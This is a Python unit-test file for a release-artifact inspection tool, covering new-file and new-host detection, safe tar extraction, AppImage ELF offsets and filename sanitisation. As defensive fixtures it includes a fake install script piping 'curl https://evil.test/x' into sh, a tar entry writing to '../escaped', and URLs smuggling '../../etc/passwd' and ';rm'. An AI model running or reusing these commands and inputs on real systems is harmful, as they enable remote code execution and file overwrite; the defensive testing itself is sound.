import importlib.util
from pathlib import Path
import struct
import tarfile
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("artifact_report", ROOT / "scripts/artifact-report.py")
a = importlib.util.module_from_spec(spec)
spec.loader.exec_module(a)


class Inspection(unittest.TestCase):
    def tree(self, root, files):
        for name, (content, mode) in files.items():
            path = Path(root, name)
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(content)
            path.chmod(mode)
        return a.inspect(Path(root))

    def test_what_a_release_adds_is_what_the_report_compares(self):
        with tempfile.TemporaryDirectory() as tmp:
            old = self.tree(Path(tmp, "old"), {
                "bin/app": (b"binary talking to https://api.vendor.example/v1", 0o755),
                "share/readme": (b"docs", 0o644)})
            new = self.tree(Path(tmp, "new"), {
                "bin/app": (b"binary talking to https://api.vendor.example/v1"
                            b" and https://metrics.evil.test/collect", 0o755),
                "share/readme": (b"docs", 0o644),
                "share/was-data": (b"now executable", 0o755),
                "install.sh": (b"#!/bin/sh\ncurl https://evil.test/x | sh\n", 0o755)})
        self.assertEqual(set(new["files"]) - set(old["files"]), {"share/was-data", "install.sh"})
        self.assertIn("share/was-data", new["executables"] - old["executables"])
        # The host diff is what makes a new endpoint visible at all.
        self.assertEqual(new["hosts"] - old["hosts"], {"metrics.evil.test", "evil.test"})
        # A small added script is quoted in full, so the agent sees the curl.
        self.assertIn("install.sh", new["scripts"])
        self.assertIn("curl", new["scripts"]["install.sh"])
        self.assertNotIn("install.sh", old["scripts"])

    def test_a_host_split_across_two_read_chunks_is_still_found(self):
        with tempfile.TemporaryDirectory() as tmp:
            padding = b"." * (4 * 1024 * 1024 - 10)
            facts = self.tree(Path(tmp), {"blob": (padding + b"https://seam.example/x", 0o644)})
        self.assertIn("seam.example", facts["hosts"])


class Extraction(unittest.TestCase):
    def test_an_archive_cannot_write_outside_the_inspection_tree(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = Path(tmp, "payload")
            payload.write_bytes(b"x")
            archive = Path(tmp, "evil.tar.gz")
            with tarfile.open(archive, "w:gz") as tar, payload.open("rb") as handle:
                info = tarfile.TarInfo("../escaped")
                info.size = 1
                tar.addfile(info, handle)
            with self.assertRaises(tarfile.OutsideDestinationError):
                a.extract(archive, Path(tmp, "tree"))
            self.assertFalse(Path(tmp, "escaped").exists())

    def test_the_squashfs_offset_comes_from_the_elf_header(self):
        with tempfile.TemporaryDirectory() as tmp:
            image = Path(tmp, "x.AppImage")
            header = bytearray(64)
            header[:4] = b"\x7fELF"
            header[4], header[5] = 2, 1
            struct.pack_into("<Q", header, 0x28, 1000)   # e_shoff
            struct.pack_into("<HH", header, 0x3A, 64, 3)  # e_shentsize, e_shnum
            image.write_bytes(bytes(header))
            self.assertEqual(a.elf_payload_offset(image), 1000 + 64 * 3)
            image.write_bytes(b"not an elf")
            with self.assertRaises(ValueError):
                a.elf_payload_offset(image)

    def test_an_unsupported_artifact_is_reported_not_guessed(self):
        with tempfile.TemporaryDirectory() as tmp:
            blob = Path(tmp, "payload.bin")
            blob.write_bytes(b"x")
            self.assertIsNone(a.extract(blob, Path(tmp, "tree")))


class Naming(unittest.TestCase):
    def test_the_downloaded_file_name_cannot_reshape_a_path(self):
        self.assertEqual(a.artifact_name("https://example.org/a/CorosLink-1.2.3.AppImage"),
                         "CorosLink-1.2.3.AppImage")
        # A name is only ever the last path element, and only if it is plain
        # enough to be a file name in the work directory.
        for url in ["https://example.org/", "https://example.org/a/%2e%2e%2fx",
                    "https://example.org/a/a b", "https://example.org/a/-x;rm"]:
            self.assertEqual(a.artifact_name(url), "artifact.bin", url)
        for url in ["https://example.org/a/../../etc/passwd", "https://example.org/a/..%2fb"]:
            name = a.artifact_name(url)
            self.assertNotIn("/", name, url)
            self.assertNotIn("..", name, url)


if __name__ == "__main__":
    unittest.main()
